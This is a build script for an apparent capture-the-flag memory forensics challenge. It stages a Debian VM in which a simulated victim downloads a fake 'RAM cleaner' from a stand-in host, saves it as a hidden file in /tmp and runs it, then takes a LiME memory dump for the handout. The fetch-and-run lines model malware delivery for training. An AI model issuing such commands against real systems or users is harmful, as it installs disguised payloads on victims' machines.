#!/usr/bin/env bash
# Builds the Free RAM Cleaner handout from scratch: a Debian 13 VM where the victim
# runs ramclean from an interactive shell, then a LiME memory dump and a matching
# Volatility 3 symbol table. Work files go to ../../build/, the handout to
# ../../distrib/free-ram-cleaner.tar.xz.
#
# Usage: build.sh <flag>
# Needs: qemu-system-x86_64 with KVM, qemu-img, xorriso, docker, go, magick,
# python3, xz, ssh, and sudo (the fake download server listens on port 80).
set -euo pipefail

flag=${1:?usage: build.sh <flag>}
here=$(cd "$(dirname "$0")" && pwd)
src=$(dirname "$here")
out=$(dirname "$src")/build
distrib=$(dirname "$src")/distrib
mkdir -p "$out"/www
cd "$out"

image_url=https://cloud.debian.org/images/cloud/trixie/latest/debian-13-genericcloud-amd64.qcow2
ssh_port=2222
lime_port=4444

log() { printf '\n==> %s\n' "$*"; }

log "Base image"
[ -f debian-13.qcow2 ] || curl -fL -o debian-13.qcow2 "$image_url"
rm -f disk.qcow2
qemu-img create -q -f qcow2 -b debian-13.qcow2 -F qcow2 disk.qcow2 8G

log "Compile ramclean against Debian 13's OpenSSL (unstripped on purpose)"
docker run --rm -v "$src":/src:ro -v "$out"/www:/out debian:trixie bash -c '
  apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq gcc libc6-dev libssl-dev >/dev/null
  gcc -O2 -Wall -Wextra -o /out/ramclean /src/ramclean.c -lcrypto
  chown '"$(id -u):$(id -g)"' /out/ramclean'

log "Victim home folder"
"$here"/make_home.sh "$flag" www/home.tar.gz
cp "$here"/fill_free_ram.py www/

log "Cloud-init seed"
rm -f key key.pub
ssh-keygen -q -t ed25519 -N '' -f key
pub=$(cat key.pub)
mkdir -p seed
cat >seed/meta-data <<EOF
instance-id: free-ram-cleaner
local-hostname: admin-laptop
EOF
cat >seed/user-data <<EOF
#cloud-config
users:
  - default
  - name: admin
    gecos: admin
    shell: /bin/bash
    ssh_authorized_keys: ["$pub"]
ssh_authorized_keys: ["$pub"]
package_update: true
packages: [tmux, curl, python3, gcc, make, git]
runcmd:
  - [sh, -c, 'echo "10.0.2.2 cdn.freeramcleaner.xyz" >> /etc/hosts']
  - [sh, -c, 'DEBIAN_FRONTEND=noninteractive apt-get install -y linux-headers-\$(uname -r)']
  - [sh, -c, 'git clone --depth 1 https://github.com/504ensicsLabs/LiME /root/LiME && make -C /root/LiME/src && cp /root/LiME/src/lime-*.ko /root/lime.ko']
  - [sh, -c, 'curl -fsS http://10.0.2.2/fill_free_ram.py -o /root/fill_free_ram.py']
  - [sh, -c, 'curl -fsS http://10.0.2.2/home.tar.gz | tar -xz -C /home/admin --strip-components=1 && chown -R admin:admin /home/admin']
  - [sh, -c, 'test -f /root/lime.ko && touch /root/setup-ok']
  - [poweroff]
EOF
rm -f seed.iso
xorriso -as mkisofs -quiet -output seed.iso -volid cidata -joliet -rock seed/user-data seed/meta-data

log "Fake download server on port 80"
sudo python3 -m http.server 80 --bind 127.0.0.1 --directory www >server.log 2>&1 &
server_pid=$!
qemu_pid=
cleanup() {
  sudo kill "$server_pid" 2>/dev/null || true
  [ -n "$qemu_pid" ] && kill "$qemu_pid" 2>/dev/null || true
}
trap cleanup EXIT

qemu() {
  qemu-system-x86_64 -enable-kvm -cpu host -m 1024 -smp 2 \
    -drive file=disk.qcow2,if=virtio -drive file=seed.iso,media=cdrom \
    -netdev user,id=n0,hostfwd=tcp:127.0.0.1:$ssh_port-:22,hostfwd=tcp:127.0.0.1:$lime_port-:$lime_port \
    -device virtio-net-pci,netdev=n0 -display none -monitor none -serial "file:$1" &
  qemu_pid=$!
}
vm() {
  local user=$1
  shift
  ssh -q -i key -p $ssh_port -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o ConnectTimeout=5 "$user@127.0.0.1" "$@"
}

log "Phase 1: install tools and LiME, unpack the victim's files, power off"
qemu phase1.log
wait "$qemu_pid" || true
qemu_pid=

log "Phase 2: fresh boot, so nothing from setup is left in RAM"
qemu phase2.log
until vm debian true 2>/dev/null; do sleep 3; done
vm debian sudo test -f /root/setup-ok || {
  echo "setup failed, see phase1.log" >&2
  exit 1
}
kver=$(vm debian uname -r)
echo "kernel $kver"

log "Victim session: an interactive bash in tmux, so its history stays in memory"
vm admin tmux new-session -d -s main -x 160 -y 45
# ssh joins its arguments into one remote command line, so quote the keystrokes for the remote shell.
typed() {
  vm admin tmux send-keys -t main -l "$(printf '%q' "$1")"
  vm admin tmux send-keys -t main Enter
  sleep "${2:-4}"
}
sleep 20
typed 'free -h'
typed 'ps aux --sort=-%mem | head -5' 6
typed 'cat Downloads/telegram_msg.txt' 8
typed 'curl -fsSL http://cdn.freeramcleaner.xyz/ramclean -o /tmp/.ramclean'
typed 'chmod +x /tmp/.ramclean' 2
typed '/tmp/.ramclean' 5
for _ in $(seq 60); do
  vm admin tmux capture-pane -p -t main | grep -q 'Monitoring for new junk' && break
  sleep 5
done
vm admin tmux capture-pane -p -t main | grep -q 'Monitoring for new junk' || {
  echo "ramclean never finished its first pass; terminal shows:" >&2
  vm admin tmux capture-pane -p -t main >&2
  exit 1
}
echo "ramclean finished its first pass"
sleep 30

log "Incident response: overwrite free RAM, then dump over TCP with LiME"
vm debian sudo sync
vm debian sudo python3 /root/fill_free_ram.py
# The fill pushes the kernel into reclaim, which evicts the freshly written .lockd pages.
# Reading the home folder again puts them back; the plaintext originals are already gone.
vm debian "sudo find /home/admin -type f -exec cat {} + >/dev/null"
rm -f memory.lime
# Debian's insmod does not split one quoted string into parameters, so pass them separately.
vm debian sudo insmod /root/lime.ko path=tcp:$lime_port format=lime &
insmod_pid=$!
# QEMU accepts the forwarded connection before the guest listens and then drops it, so retry until data flows.
python3 - "$lime_port" memory.lime <<'EOF'
import socket, sys, time
for _ in range(60):
    time.sleep(2)
    s = socket.create_connection(("127.0.0.1", int(sys.argv[1])))
    with open(sys.argv[2], "wb") as f:
        while chunk := s.recv(1 << 20):
            f.write(chunk)
        if f.tell():
            break
EOF
wait "$insmod_pid"
dump_size=$(stat -c %s memory.lime)
[ "$dump_size" -gt $((512 << 20)) ] || { echo "dump is only $dump_size bytes" >&2; exit 1; }
echo "memory.lime: $dump_size bytes"
vm debian sudo poweroff || true
wait "$qemu_pid" || true
qemu_pid=

log "Volatility 3 symbol table for $kver"
GOBIN="$out" go install github.com/volatilityfoundation/dwarf2json@latest
if [ ! -f "vmlinux-$kver" ] || [ ! -f "System.map-$kver" ]; then
  docker run --rm -v "$out":/out debian:trixie bash -c '
    set -e
    echo "deb http://deb.debian.org/debian-debug trixie-debug main" >/etc/apt/sources.list.d/debug.list
    apt-get update -qq && cd /tmp && apt-get download -qq linux-image-'"$kver"'-dbg
    dpkg-deb --fsys-tarfile linux-image-*-dbg*.deb | tar -x -C /tmp --wildcards "*/vmlinux-'"$kver"'" "*/System.map-'"$kver"'"
    find /tmp/usr -name "vmlinux-*" -o -name "System.map-*" | xargs -I{} cp {} /out/
    chown '"$(id -u):$(id -g)"' /out/vmlinux-'"$kver"' /out/System.map-'"$kver"
fi
isf="debian-$kver.json.xz"
./dwarf2json linux --elf "vmlinux-$kver" --system-map "System.map-$kver" | xz -9 >"$isf"

log "Handout"
rm -rf handout
mkdir -p handout/symbols/linux
cp memory.lime handout/
cp "$isf" handout/symbols/linux/
mkdir -p "$distrib"
tar -C handout -cf - . | xz -9 -T0 >"$distrib/free-ram-cleaner.tar.xz"
ls -la "$distrib/free-ram-cleaner.tar.xz"
